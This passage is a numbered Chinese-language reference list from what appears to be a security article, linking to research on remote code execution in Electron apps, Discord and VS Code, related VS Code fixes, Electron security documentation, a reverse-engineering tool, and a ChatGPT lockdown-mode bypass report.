- [11] [利用过时的 Electron 功能在一款知名日本聊天工具中实现 RCE](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord 桌面版——远程代码执行](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code——受限模式下的远程代码执行（CVE-2021-43908）](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [通过 VS Code Webview 键盘事件注入一键窃取 GitHub Token](https://blog.ammaraskar.com/github-token-stealing)
- [15] [VS Code 问题 #319593：Webview 可以在主工作台中触发任意键盘快捷键](https://github.com/microsoft/vscode/issues/319593)
- [16] [VS Code PR #319705：确认笔记本的打开操作，并停止接受调用方提供的 installExtension 上下文](https://github.com/microsoft/vscode/pull/319705)
- [17] [VS Code PR #319813：阻止在笔记本 Webview 中以编程方式重新派发按键和点击事件](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89／本地工作区扩展](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom：我是如何在两周内入侵所有主流 IDE 的](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt：攻陷流行的桌面应用，同时揭示 Electron 上的新攻击面](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Electron 安全性](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [Electron BrowserWindow webPreferences](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA：逆向工程任何事物](https://github.com/morluto/rea)
- [24] [REA JavaScript 构件重建](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [REA 跨层 JavaScript 应用工作流程](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research——ChatGPT 锁定模式绕过](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
